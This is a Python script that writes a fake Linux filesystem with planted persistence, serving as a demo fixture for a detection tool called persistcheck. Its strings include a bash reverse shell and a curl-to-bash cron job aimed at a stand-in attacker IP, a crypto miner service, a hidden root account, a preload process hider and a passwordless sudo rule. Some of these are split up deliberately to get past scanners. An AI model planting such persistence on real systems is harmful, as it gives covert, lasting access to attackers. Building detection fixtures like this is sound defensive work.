"""
Builds a fake Linux filesystem with persistence planted in it, so you can see
persistcheck work without infecting anything.

It writes plain text files into a folder (demo_root by default). Nothing is
installed, scheduled or run. The "attacker" IP is from a documentation range
and the commands are only text in files that no system ever reads.

The nasty strings are glued together from pieces on purpose, so the source
file itself doesn't look like a reverse shell to antivirus or GitHub scanners.

Usage:
    python make_demo_root.py              # writes ./demo_root
    python make_demo_root.py /tmp/fake    # writes somewhere else
"""

from __future__ import annotations

import sys
from pathlib import Path

C2 = "203.0.113.66"   # documentation range, belongs to nobody

# Building blocks, joined at runtime.
DEV_TCP = "/dev/" + "tcp/" + C2 + "/4444"
REV_SHELL = "bash " + "-i >& " + DEV_TCP + " 0>&1"
CURL_SH = "curl -s http://" + C2 + "/x.sh " + "| " + "bash"
MINER = "/tmp/.cache/" + "xm" + "rig -o stratum" + "+tcp://" + C2 + ":3333"

FAKE_KEY = "AAAAC3NzaC1lZDI1NTE5AAAAIDemoKeyDemoKeyDemoKeyDemoKeyDemoKey0001"
FAKE_KEY2 = "AAAAC3NzaC1lZDI1NTE5AAAAIDemoKeyDemoKeyDemoKeyDemoKeyDemoKey0002"

FILES = {
    # ---- clean, normal looking files (these should NOT be flagged) ----
    "etc/passwd": (
        "root:x:0:0:root:/root:/bin/bash\n"
        "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
        "tojii:x:1000:1000:tojii:/home/tojii:/bin/bash\n"
        # planted: a second root account
        "sysupdate:x:0:0::/var/lib/sysupdate:/bin/bash\n"
    ),
    "etc/crontab": (
        "SHELL=/bin/sh\n"
        "# m h dom mon dow user command\n"
        "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
        # planted: download and run every 10 minutes
        "*/10 * * * * root " + CURL_SH + "\n"
    ),
    "etc/cron.daily/logrotate": "#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n",
    "etc/systemd/system/nginx.service": (
        "[Unit]\nDescription=nginx\n\n[Service]\n"
        "ExecStart=/usr/sbin/nginx -g 'daemon off;'\n\n[Install]\nWantedBy=multi-user.target\n"
    ),
    "etc/profile": "if [ -d /etc/profile.d ]; then\n  for i in /etc/profile.d/*.sh; do . $i; done\nfi\n",
    "home/tojii/.bashrc": "alias ll='ls -la'\nexport PATH=$HOME/bin:$PATH\n",
    "home/tojii/.ssh/authorized_keys": f"ssh-ed25519 {FAKE_KEY} tojii@laptop\n",

    # ---- planted persistence ----
    "var/spool/cron/crontabs/tojii": "@reboot " + REV_SHELL + "\n",
    "etc/systemd/system/dbus-helper.service": (
        "[Unit]\nDescription=D-Bus helper\n\n[Service]\n"
        "ExecStart=" + MINER + "\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n"
    ),
    "home/tojii/.config/systemd/user/sync.service": (
        "[Service]\nExecStart=/bin/sh -c 'echo ZWNobyBoaQ== | base64 -d | sh'\n"
    ),
    "root/.bashrc": "export HISTFILE=/dev/null\nalias sudo='/tmp/.s'\n",
    "etc/rc.local": "#!/bin/sh\nnohup /dev/shm/.x &\nexit 0\n",
    "etc/ld.so.preload": "/usr/lib/libprocesshider.so\n",
    "root/.ssh/authorized_keys": f'command="/tmp/.k" ssh-ed25519 {FAKE_KEY2} backup@nowhere\n',
    "home/tojii/.ssh/authorized_keys2": f"ssh-ed25519 {FAKE_KEY2} old@key\n",
    "etc/sudoers.d/90-tmp": "tojii ALL=(ALL) NOPASSWD: ALL\n",
}


def build(target: Path) -> Path:
    for rel, content in FILES.items():
        path = target / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content, encoding="utf-8")
    return target


if __name__ == "__main__":
    out = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).parent / "demo_root"
    build(out)
    print(f"Fake filesystem with planted persistence written to {out}")
    print(f"Now run: python -m persistcheck.cli --root {out}")
